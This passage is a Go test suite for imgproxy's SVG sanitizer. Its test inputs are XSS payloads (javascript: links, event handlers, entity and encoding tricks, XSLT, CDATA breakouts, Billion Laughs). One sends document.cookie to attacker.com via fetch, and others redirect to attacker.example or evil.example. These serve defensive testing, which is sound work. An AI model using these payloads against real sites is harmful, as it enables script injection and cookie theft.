package svg_test

import (
	"bytes"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/suite"
	"golang.org/x/net/html"

	"github.com/imgproxy/imgproxy/v4/imagedata"
	"github.com/imgproxy/imgproxy/v4/imagetype"
	"github.com/imgproxy/imgproxy/v4/options"
	"github.com/imgproxy/imgproxy/v4/processing/svg"
	"github.com/imgproxy/imgproxy/v4/testutil"
)

type SvgTestSuite struct {
	suite.Suite

	testData *testutil.TestDataProvider
}

func (s *SvgTestSuite) SetupSuite() {
	s.testData = testutil.NewTestDataProvider(s.T)
}

func (s *SvgTestSuite) readTestFile(name string) imagedata.ImageData {
	data := s.testData.Read(name)
	return imagedata.NewFromBytesWithFormat(imagetype.SVG, data)
}

func (s *SvgTestSuite) compare(expected, actual imagedata.ImageData) {
	expectedData, err := io.ReadAll(expected.Reader())
	s.Require().NoError(err)

	actualData, err := io.ReadAll(actual.Reader())
	s.Require().NoError(err)

	// Trim whitespace to not care about ending newlines in test files
	expectedData = bytes.TrimSpace(expectedData)
	actualData = bytes.TrimSpace(actualData)

	s.Require().Equal(expectedData, actualData)
}

func (s *SvgTestSuite) TestSanitize() {
	origin := s.readTestFile("test1.svg")
	defer origin.Close()

	expected := s.readTestFile("test1.sanitized.svg")
	defer expected.Close()

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	actual, err := svgProc.Process(options.New(), origin)
	s.Require().NoError(err)
	defer actual.Close()

	s.compare(expected, actual)
}

func (s *SvgTestSuite) TestSanitizeAnimation() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	tests := []struct {
		name     string
		in       string
		expected string
	}{
		{
			name:     "animate href",
			in:       `<svg><a href="#"><animate attributeName="href" to="javascript:alert(1)"/><text>x</text></a></svg>`,
			expected: `<svg><a href="#"><text>x</text></a></svg>`,
		},
		{
			name:     "set xlink:href",
			in:       `<svg><a href="#"><set attributeName="xlink:href" to="javascript:alert(1)"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "uppercase with spaces",
			in:       `<svg><a href="#"><animate attributeName=" HREF " to="x"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "hex char ref",
			in:       `<svg><a href="#"><animate attributeName="&#x68;ref" to="javascript:alert(1)"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "decimal char ref",
			in:       `<svg><a href="#"><animate attributeName="&#104;ref" to="javascript:alert(1)"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "char ref in namespaced name",
			in:       `<svg><a href="#"><animate attributeName="xlink:&#x68;ref" to="javascript:alert(1)"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "set with uppercase char ref",
			in:       `<svg><a href="#"><set attributeName="&#x48;REF" to="javascript:alert(1)"/></a></svg>`,
			expected: `<svg><a href="#"/></svg>`,
		},
		{
			name:     "animate onclick",
			in:       `<svg><rect><animate attributeName="onclick" to="alert(1)"/></rect></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "set onload",
			in:       `<svg><rect><set attributeName="onload" to="alert(1)"/></rect></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "event attr with char ref",
			in:       `<svg><rect><animate attributeName="&#111;nclick" to="alert(1)"/></rect></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "event attr with uppercase char ref",
			in:       `<svg><rect><set attributeName="&#x4F;NCLICK" to="alert(1)"/></rect></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "event attr with prefix",
			in:       `<svg><rect><animate attributeName="xlink:onclick" to="alert(1)"/></rect></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "other attribute kept",
			in:       `<svg><rect><animate attributeName="opacity" to="0"/></rect></svg>`,
			expected: `<svg><rect><animate attributeName="opacity" to="0"/></rect></svg>`,
		},
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.expected))
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

func (s *SvgTestSuite) TestSanitizeEventAttrs() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	tests := []struct {
		name     string
		in       string
		expected string
	}{
		{
			name:     "onclick",
			in:       `<svg><rect onclick="alert(1)" fill="red"/></svg>`,
			expected: `<svg><rect fill="red"/></svg>`,
		},
		{
			name:     "mixed case",
			in:       `<svg><rect OnClIcK="a()" ONLOAD="b()" fill="red"/></svg>`,
			expected: `<svg><rect fill="red"/></svg>`,
		},
		{
			name:     "namespaced",
			in:       `<svg xmlns:xlink="http://www.w3.org/1999/xlink"><rect xlink:onfoo="a()" fill="red"/></svg>`,
			expected: `<svg xmlns:xlink="http://www.w3.org/1999/xlink"><rect fill="red"/></svg>`,
		},
		{
			name:     "unlisted event",
			in:       `<svg><rect onfuturething="a()" fill="red"/></svg>`,
			expected: `<svg><rect fill="red"/></svg>`,
		},
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.expected))
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

func (s *SvgTestSuite) TestSanitizeHref() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	tests := []struct {
		name     string
		in       string
		expected string
	}{
		{
			name:     "tab entity in scheme",
			in:       `<svg><a href="java&#9;script:alert(1)"><text>x</text></a></svg>`,
			expected: `<svg><a><text>x</text></a></svg>`,
		},
		{
			name:     "DOCTYPE entity expanding to javascript",
			in:       `<!DOCTYPE svg [<!ENTITY j "javascript:alert(1)">]><svg><a href="&j;"><text>x</text></a></svg>`,
			expected: `<svg><a><text>x</text></a></svg>`,
		},
		{
			name: "DOCTYPE entity with the reported payload",
			in: `<!DOCTYPE svg [<!ENTITY x "javascript:console.log('PWNED_DTD_REALIMGPROXY');void(0)">]>` +
				`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100">` +
				`<a href="&x;"><text x="10" y="50">click dtd</text></a></svg>`,
			expected: `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100">` +
				`<a><text x="10" y="50">click dtd</text></a></svg>`,
		},
		{
			name: "DOCTYPE entity in xlink:href",
			in: `<!DOCTYPE svg [<!ENTITY j "javascript:alert(1)">]>` +
				`<svg xmlns:xlink="http://www.w3.org/1999/xlink">` +
				`<a xlink:href="&j;"><text>x</text></a></svg>`,
			expected: `<svg xmlns:xlink="http://www.w3.org/1999/xlink"><a><text>x</text></a></svg>`,
		},
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.expected))
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

// TestSanitizeNestedEntities checks that entities are expanded only once:
// a nested reference must not be expanded recursively
func (s *SvgTestSuite) TestSanitizeLists() {
	tests := []struct {
		name     string
		tags     []string
		attrs    []string
		in       string
		expected string
	}{
		{
			name:     "remove tag",
			tags:     []string{"-circle"},
			in:       `<svg><circle r="1"/><rect width="1"/></svg>`,
			expected: `<svg><rect width="1"/></svg>`,
		},
		{
			name:     "replace tags",
			tags:     []string{"svg", "g", "rect"},
			in:       `<svg><g><circle r="1"/><rect width="1"/></g></svg>`,
			expected: `<svg><g><rect width="1"/></g></svg>`,
		},
		{
			name:     "replace tags and add",
			tags:     []string{"svg", "rect", "+circle"},
			in:       `<svg><circle r="1"/><rect width="1"/><path d="M0 0"/></svg>`,
			expected: `<svg><circle r="1"/><rect width="1"/></svg>`,
		},
		{
			name:     "script is removed by default",
			in:       `<svg><script>alert(1)</script><rect/></svg>`,
			expected: `<svg><rect/></svg>`,
		},
		{
			name:     "script can be explicitly allowed",
			tags:     []string{"+script"},
			in:       `<svg><script>alert(1)</script><rect/></svg>`,
			expected: `<svg><script>alert(1)</script><rect/></svg>`,
		},
		{
			name:     "event handler can't be allowed",
			attrs:    []string{"+onclick"},
			in:       `<svg><rect onclick="alert(1)" width="1"/></svg>`,
			expected: `<svg><rect width="1"/></svg>`,
		},
		{
			name:     "unsafe attribute value dropped",
			in:       `<svg><rect id="x</style>y" width="1"/></svg>`,
			expected: `<svg><rect width="1"/></svg>`,
		},
		{
			name:     "remove attr",
			attrs:    []string{"-fill"},
			in:       `<svg><rect fill="red" stroke="blue"/></svg>`,
			expected: `<svg><rect stroke="blue"/></svg>`,
		},
		{
			name:     "replace attrs",
			attrs:    []string{"width", "height"},
			in:       `<svg><rect fill="red" width="1" height="2"/></svg>`,
			expected: `<svg><rect width="1" height="2"/></svg>`,
		},
		{
			name:     "add attr",
			attrs:    []string{"+foo"},
			in:       `<svg><rect foo="1" bar="2"/></svg>`,
			expected: `<svg><rect foo="1"/></svg>`,
		},
		{
			name:     "replace attrs with modifiers",
			attrs:    []string{"width", "fill", "+height", "-fill"},
			in:       `<svg><rect fill="red" width="1" height="2" stroke="blue"/></svg>`,
			expected: `<svg><rect width="1" height="2"/></svg>`,
		},
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			config := svg.NewDefaultConfig()
			config.AllowedTags = tt.tags
			config.AllowedAttrs = tt.attrs
			s.Require().NoError(config.Validate())

			svgProc := svg.New(&config)

			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.expected))
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

func (s *SvgTestSuite) TestSanitizeNestedEntities() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(
		`<!DOCTYPE svg [<!ENTITY a "javascript:"><!ENTITY b "&a;alert(1)">]>`+
			`<svg><a href="&b;"><text>x</text></a></svg>`,
	))
	defer in.Close()

	out, err := svgProc.Process(options.New(), in)
	s.Require().NoError(err)
	defer out.Close()

	data, err := io.ReadAll(out.Reader())
	s.Require().NoError(err)

	s.Require().NotContains(string(data), "javascript:")
	s.Require().NotContains(string(data), "DOCTYPE")
}

// TestSanitizeBillionLaughs checks that the "Billion Laughs" payload
// is not expanded recursively into a huge document
func (s *SvgTestSuite) TestSanitizeBillionLaughs() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	var sb strings.Builder

	sb.WriteString(`<!DOCTYPE svg [<!ENTITY lol "lol">`)

	prev := "lol"
	for i := range 8 {
		name := fmt.Sprintf("lol%d", i+1)
		fmt.Fprintf(&sb, `<!ENTITY %s "%s">`, name, strings.Repeat("&"+prev+";", 10))
		prev = name
	}

	fmt.Fprintf(&sb, `]><svg><text>&%s;</text></svg>`, prev)

	in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(sb.String()))
	defer in.Close()

	out, err := svgProc.Process(options.New(), in)
	s.Require().NoError(err)
	defer out.Close()

	size, err := out.Size()
	s.Require().NoError(err)
	s.Require().Less(size, 4<<10)
}

// TestSanitizeSpacedEncoding checks that the encoding declaration is respected
// when there are spaces around "=", which XML allows. Otherwise, the sanitizer
// checks raw bytes while browsers check the decoded ones.
func (s *SvgTestSuite) TestSanitizeSpacedEncoding() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	const decl = `<?xml version="1.0" encoding = "ISO-2022-JP"?>`

	tests := []struct {
		name      string
		in        string
		contains  string
		forbidden []string
	}{
		{
			name:      "text is converted to UTF-8",
			in:        decl + "<svg><text>\x1b$B$\"\x1b(B</text><rect/></svg>",
			contains:  "<text>あ</text>",
			forbidden: []string{"\x1b", "ISO-2022-JP"},
		},
		{
			// Between "ESC $ B" and "ESC ( B", every two bytes are a single character.
			// In raw bytes, <image> is a part of the class attribute value.
			// After decoding, the quotes are gone and <image> is an element.
			name: "markup hidden with escape sequences",
			in: decl + "<svg><g id=\"\x1b$B\"class='\x1b(B\"/>" +
				`<image href="x" onerror="alert(1)"/>` +
				"<g id=\"\x1b$B'color=\"\x1b(B\"/><rect/></svg>",
			contains:  "<rect",
			forbidden: []string{"\x1b", "ISO-2022-JP", "onerror"},
		},
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			out, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer out.Close()

			data, err := io.ReadAll(out.Reader())
			s.Require().NoError(err)

			for _, f := range tt.forbidden {
				s.Require().NotContains(string(data), f)
			}

			s.Require().Contains(string(data), tt.contains)
		})
	}
}

// TestSanitizeEncodedNamespace checks that the allowlists can't be skipped by
// writing the SVG namespace URI with a character reference
func (s *SvgTestSuite) TestSanitizeEncodedNamespace() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(
		`<svg xmlns="http://www.w3.org/2000/sv&#103;"><unknown/><rect unknownattr="1" width="1"/></svg>`,
	))
	defer in.Close()

	out, err := svgProc.Process(options.New(), in)
	s.Require().NoError(err)
	defer out.Close()

	data, err := io.ReadAll(out.Reader())
	s.Require().NoError(err)

	s.Require().NotContains(string(data), "<unknown")
	s.Require().NotContains(string(data), "unknownattr")
	s.Require().Contains(string(data), "<rect")
}

// TestSanitizeMaliciousPayloads runs complete malicious SVGs through the sanitizer
// with the default config.
//
// The tests check that the dangerous part is gone rather than compare the whole
// output, so they don't depend on how exactly it is removed. Every payload also
// has a harmless <rect> that must survive.
func (s *SvgTestSuite) TestSanitizeMaliciousPayloads() {
	tests := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{
			name: "javascript href",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<a href="javascript:fetch('https://attacker.com/?c='+document.cookie)">` +
				`<rect width="200" height="100" fill="blue"/><text y="50">Click me</text></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "tab reference in href scheme",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100">` +
				`<a href="java&#9;script:console.log('PWNED');void(0)"><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"script:", "PWNED"},
		},
		{
			name: "animate href to javascript",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100"><a href="#">` +
				`<animate attributeName="href" to="javascript:console.log('PWNED');void(0)" begin="0.2s" dur="1s" fill="freeze"/>` +
				`<rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "javascript href from DOCTYPE entity",
			in: `<!DOCTYPE svg [<!ENTITY x "javascript:console.log('PWNED');void(0)">]>` +
				`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100">` +
				`<a href="&x;"><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"javascript:", "DOCTYPE", "&x;"},
		},
		{
			name: "pointer capture event handlers",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<rect width="10" height="10" ongotpointercapture="alert(1)" onlostpointercapture="alert(1)"/></svg>`,
			forbidden: []string{"pointercapture", "alert"},
		},
		{
			name: "set with decimal reference in attributeName",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="300" height="100"><a id="l" href="#">` +
				`<set attributeName="hre&#102;" to="javascript:alert('XSS:'+document.domain)"/>` +
				`<rect width="300" height="100" fill="red"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "animate with hex reference in attributeName",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="400" height="200"><a href="#" id="target">` +
				`<animate attributeName="&#x68;ref" to="javascript:void(window.__xss=1)" begin="0.2s" dur="1s" fill="freeze"/>` +
				`<rect x="10" y="10" width="380" height="180" fill="#44aa44"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "uppercase script tag",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<SCRIPT>alert(1)</SCRIPT><rect width="10" height="10"/></svg>`,
			forbidden: []string{"SCRIPT", "alert"},
		},
		{
			name: "uppercase use tag with external href",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<USE href="https://evil.example/x.svg#x"/><rect width="10" height="10"/></svg>`,
			forbidden: []string{"evil.example"},
		},
		{
			name: "uppercase href attribute",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<a HREF="javascript:alert(1)"><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "uppercase animate tag",
			in: `<svg xmlns="http://www.w3.org/2000/svg"><a href="#">` +
				`<ANIMATE attributeName="href" to="javascript:alert(1)"/><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "lowercase attributename attribute",
			in: `<svg xmlns="http://www.w3.org/2000/svg"><a href="#">` +
				`<animate attributename="href" to="javascript:alert(1)"/><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "object inside foreignObject",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">` +
				`<foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml">` +
				`<object data="data:text/html,%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E"></object>` +
				`</body></foreignObject><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<object", "data:text/html"},
		},
		{
			name: "embed inside foreignObject",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">` +
				`<foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml">` +
				`<embed src="data:text/html,%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E"/>` +
				`</body></foreignObject><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<embed", "data:text/html"},
		},
		{
			name: "XSLT from embedded stylesheet",
			in: `<?xml-stylesheet type="text/xsl" href="#x"?>` +
				`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">` +
				`<xsl:stylesheet id="x" version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">` +
				`<xsl:template match="/"><html><body><script>alert(document.domain)</script></body></html></xsl:template>` +
				`</xsl:stylesheet><rect width="10" height="10"/></svg>`,
			forbidden: []string{"xml-stylesheet", "<script"},
		},
		{
			name: "meta refresh inside foreignObject",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">` +
				`<foreignObject width="100" height="100"><head xmlns="http://www.w3.org/1999/xhtml">` +
				`<meta http-equiv="refresh" content="0;url=https://attacker.example/"/>` +
				`</head></foreignObject><rect width="10" height="10"/></svg>`,
			forbidden: []string{"http-equiv", "attacker.example"},
		},
		{
			name: "XSLT from the document itself via fragment",
			in: `<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="#"?>` +
				`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" ` +
				`xsl:version="1.0" width="300" height="100">` +
				`<xsl:element name="script" namespace="http://www.w3.org/1999/xhtml">alert('XSLT:'+document.domain)</xsl:element>` +
				`<rect width="10" height="10"/></svg>`,
			forbidden: []string{"xml-stylesheet"},
		},
		{
			name: "XSLT from the document itself via query",
			in: `<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="?"?>` +
				`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" ` +
				`xsl:version="1.0" width="100" height="100"><rect width="10" height="10"/>` +
				`<xsl:element name="script" namespace="http://www.w3.org/2000/svg">alert(1)</xsl:element></svg>`,
			forbidden: []string{"xml-stylesheet"},
		},
		{
			name: "xml-stylesheet inside an element",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<g><?xml-stylesheet type="text/xsl" href="?"?><rect width="10" height="10"/></g></svg>`,
			forbidden: []string{"xml-stylesheet"},
		},
		{
			name: "frame with javascript src",
			in: `<svg xmlns="http://www.w3.org/2000/svg" width="300" height="100">` +
				`<rect width="1" height="1"/><foreignObject width="300" height="100">` +
				`<frameset xmlns="http://www.w3.org/1999/xhtml">` +
				`<frame src="javascript:parent.alert('FRM:'+parent.document.domain)"/></frameset></foreignObject></svg>`,
			forbidden: []string{"javascript:"},
		},
		{
			name: "tab reference without semicolon in href",
			in: `<svg xmlns="http://www.w3.org/2000/svg">` +
				`<a href="jav&#9ascript:alert(document.cookie)"><rect width="10" height="10"/></a></svg>`,
			forbidden: []string{"ascript:"},
		},
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			out, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer out.Close()

			data, err := io.ReadAll(out.Reader())
			s.Require().NoError(err)

			for _, f := range tt.forbidden {
				s.Require().NotContains(string(data), f)
			}

			s.Require().Contains(string(data), "<rect")
		})
	}
}

// TestSanitizeForeignContent checks HTML elements and attributes that are
// dangerous even though they are not in the SVG namespace
func (s *SvgTestSuite) TestSanitizeForeignContent() {
	tests := []struct {
		name     string
		in       string
		expected string
	}{
		{
			name:     "base",
			in:       `<base href="https://evil.example/"/>`,
			expected: ``,
		},
		{
			name:     "link",
			in:       `<link rel="stylesheet" href="https://evil.example/x.css"/>`,
			expected: ``,
		},
		{
			name:     "formaction",
			in:       `<button form="login" formaction="javascript:alert(1)">x</button>`,
			expected: `<button form="login">x</button>`,
		},
		{
			name:     "uppercase formaction",
			in:       `<button FORMACTION="https://evil.example/">x</button>`,
			expected: `<button>x</button>`,
		},
		{
			name:     "javascript src",
			in:       `<img src="java&#9script:alert(1)"/>`,
			expected: `<img/>`,
		},
		{
			name:     "regular content is kept",
			in:       `<p class="a">x<img src="data:image/png;base64,AAAA"/><img src="https://example.com/x.png"/></p>`,
			expected: `<p class="a">x<img src="data:image/png;base64,AAAA"/><img src="https://example.com/x.png"/></p>`,
		},
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	wrap := func(content string) []byte {
		return []byte(
			`<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><div xmlns="http://www.w3.org/1999/xhtml">` +
				content + `<br/></div></foreignObject></svg>`,
		)
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, wrap(tt.in))
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := imagedata.NewFromBytesWithFormat(imagetype.SVG, wrap(tt.expected))
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

// TestSanitizeInlined checks payloads that are harmless as XML but turn into
// live markup when the SVG is inlined into an HTML page
func (s *SvgTestSuite) TestSanitizeInlined() {
	const payload = `<img src="x" onerror="alert(1)">`

	tests := []struct {
		name string
		in   string
	}{
		{"abruptly closed comment", `<svg><!-->` + payload + `--><rect/></svg>`},
		{"abruptly closed comment with a dash", `<svg><!--->` + payload + `--><rect/></svg>`},
		{"comment outside of the root", `<!-->` + payload + `--><svg><rect/></svg>`},
		{"processing instruction", `<svg><?x >` + payload + `?><rect/></svg>`},
		{"xml declaration", `<?xml >` + payload + `?><svg><rect/></svg>`},
		{
			"comment inside an HTML style",
			`<svg><foreignObject><style xmlns="http://www.w3.org/1999/xhtml">a{}<!-- </style>` + payload +
				` --></style></foreignObject><rect/></svg>`,
		},
		{
			"CDATA inside an HTML element",
			`<svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml"><![CDATA[>` + payload +
				`]]></div></foreignObject><rect/></svg>`,
		},
		{
			"CDATA inside an HTML style",
			`<svg><foreignObject><style xmlns="http://www.w3.org/1999/xhtml"><![CDATA[</style>` + payload +
				`]]></style></foreignObject><rect/></svg>`,
		},
		{
			"CDATA inside a style in foreignObject",
			`<svg><foreignObject><style><![CDATA[</style>` + payload +
				`]]></style></foreignObject><rect/></svg>`,
		},
		{
			"CDATA inside a style in desc",
			`<svg><desc><style><![CDATA[</style>` + payload +
				`]]></style></desc><rect/></svg>`,
		},
		{
			"CDATA inside a style after a breakout element",
			`<svg><rect/><p xmlns="http://www.w3.org/1999/xhtml"></p><style><![CDATA[</style>` + payload +
				`]]></style></svg>`,
		},
		{
			"CDATA inside a style after a breakout font",
			`<svg><rect/><font color="red"></font><style><![CDATA[</style>` + payload +
				`]]></style></svg>`,
		},
		{
			"CDATA inside a style after a breakout child",
			`<svg><rect/><style><p xmlns="http://www.w3.org/1999/xhtml"></p><![CDATA[>` + payload +
				`]]></style></svg>`,
		},
		{
			"CDATA inside a prefixed style",
			`<s:svg xmlns:s="http://www.w3.org/2000/svg"><rect/><s:style><![CDATA[>` + payload +
				`]]></s:style></s:svg>`,
		},
		{
			"CDATA inside a style in textarea",
			`<svg><rect/><foreignObject><textarea xmlns="http://www.w3.org/1999/xhtml"><style><![CDATA[</textarea>` + payload +
				`]]></style></textarea></foreignObject></svg>`,
		},
		{
			"attribute of an element with a leading colon",
			`<svg xmlns="http://www.w3.org/2000/svg"><:g id='` + payload + `'/><rect/></svg>`,
		},
		{
			"attribute of an SVG element with an underscore prefix",
			`<svg xmlns="http://www.w3.org/2000/svg" xmlns:_="http://www.w3.org/2000/svg"><_:g id='` + payload +
				`'/><rect/></svg>`,
		},
		{
			"attribute of an SVG element with a non-ASCII prefix",
			`<svg xmlns="http://www.w3.org/2000/svg" xmlns:é="http://www.w3.org/2000/svg"><é:g id='` + payload +
				`'/><rect/></svg>`,
		},
		{
			"entity in an attribute of a foreign element with an underscore",
			`<!DOCTYPE svg [<!ENTITY p '` + payload + `'>]>` +
				`<svg xmlns="http://www.w3.org/2000/svg"><_x xmlns="urn:x" a="&p;"/><rect/></svg>`,
		},
		{
			"attribute of a foreign element with a leading digit",
			`<svg xmlns="http://www.w3.org/2000/svg"><0x xmlns="urn:x" a='` + payload + `'/><rect/></svg>`,
		},
		{"uppercase xlink:href", `<svg><a xlink:HREF="javascript:alert(1)"><rect/></a></svg>`},
		{
			"tab reference without semicolon in attributeName",
			`<svg><a href="#"><animate attributeName="&#9href" to="javascript:alert(1)"/><rect/></a></svg>`,
		},
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			out, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer out.Close()

			doc, err := html.Parse(out.Reader())
			s.Require().NoError(err)

			hasRect := false

			for n := range doc.Descendants() {
				hasRect = hasRect || n.Data == "rect"

				for _, attr := range n.Attr {
					s.Require().False(strings.HasPrefix(attr.Key, "on"), "<%s> has %s", n.Data, attr.Key)
					s.Require().NotContains(attr.Val, "javascript:", "<%s> has unsafe %s", n.Data, attr.Key)
				}
			}

			s.Require().True(hasRect)
		})
	}
}

// TestSanitizeInvalidComment checks that a comment HTML parsers end at "--!>" is rejected
func (s *SvgTestSuite) TestSanitizeInvalidComment() {
	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(
		`<svg><!-- --!><script>alert(1)</script> --><rect/></svg>`,
	))
	defer in.Close()

	_, err := svgProc.Process(options.New(), in)
	s.Require().ErrorAs(err, new(svg.SanitizeError))
}

// TestSanitizeCData checks that only safe CDATA inside <style> is kept
func (s *SvgTestSuite) TestSanitizeCData() {
	tests := []struct {
		name     string
		in       string
		expected string
	}{
		{
			name:     "style",
			in:       `<style><![CDATA[g > a { content: "&" }]]></style>`,
			expected: `<style><![CDATA[g > a { content: "&" }]]></style>`,
		},
		{
			name:     "style with whitespace around CDATA",
			in:       "<style>\n<![CDATA[\n.a{fill:red}\n]]>\n</style>",
			expected: "<style>\n<![CDATA[\n.a{fill:red}\n]]>\n</style>",
		},
		{
			name:     "style with multiple CDATA sections",
			in:       `<style><![CDATA[a > b {}]]><![CDATA[c{content:"<b>"}]]></style>`,
			expected: `<style><![CDATA[a > b {}]]>c{content:"&lt;b&gt;"}</style>`,
		},
		{
			name:     "style with < in CDATA",
			in:       `<style><![CDATA[g > a { content: "<&" }]]></style>`,
			expected: `<style>g &gt; a { content: "&lt;&amp;" }</style>`,
		},
		{
			name:     "style with media ranges in CDATA",
			in:       `<style><![CDATA[@media (width < 100px) { a{} } @media (100px <= width <= 200px) { a{} }]]></style>`,
			expected: `<style>@media (width &lt; 100px) { a{} } @media (100px &lt;= width &lt;= 200px) { a{} }</style>`,
		},
		{
			name:     "style with a space after < in CDATA",
			in:       `<style><![CDATA[a { content: "< img src=x>< /style>" }]]></style>`,
			expected: `<style>a { content: "&lt; img src=x&gt;&lt; /style&gt;" }</style>`,
		},
		{
			name:     "style with < at the end of CDATA",
			in:       `<style><![CDATA[a{} <]]></style>`,
			expected: `<style>a{} &lt;</style>`,
		},
		{
			name:     "style with an opening tag in CDATA",
			in:       `<style><![CDATA[a { content: "<B>" }]]></style>`,
			expected: `<style>a { content: "&lt;B&gt;" }</style>`,
		},
		{
			name:     "style with a comment in CDATA",
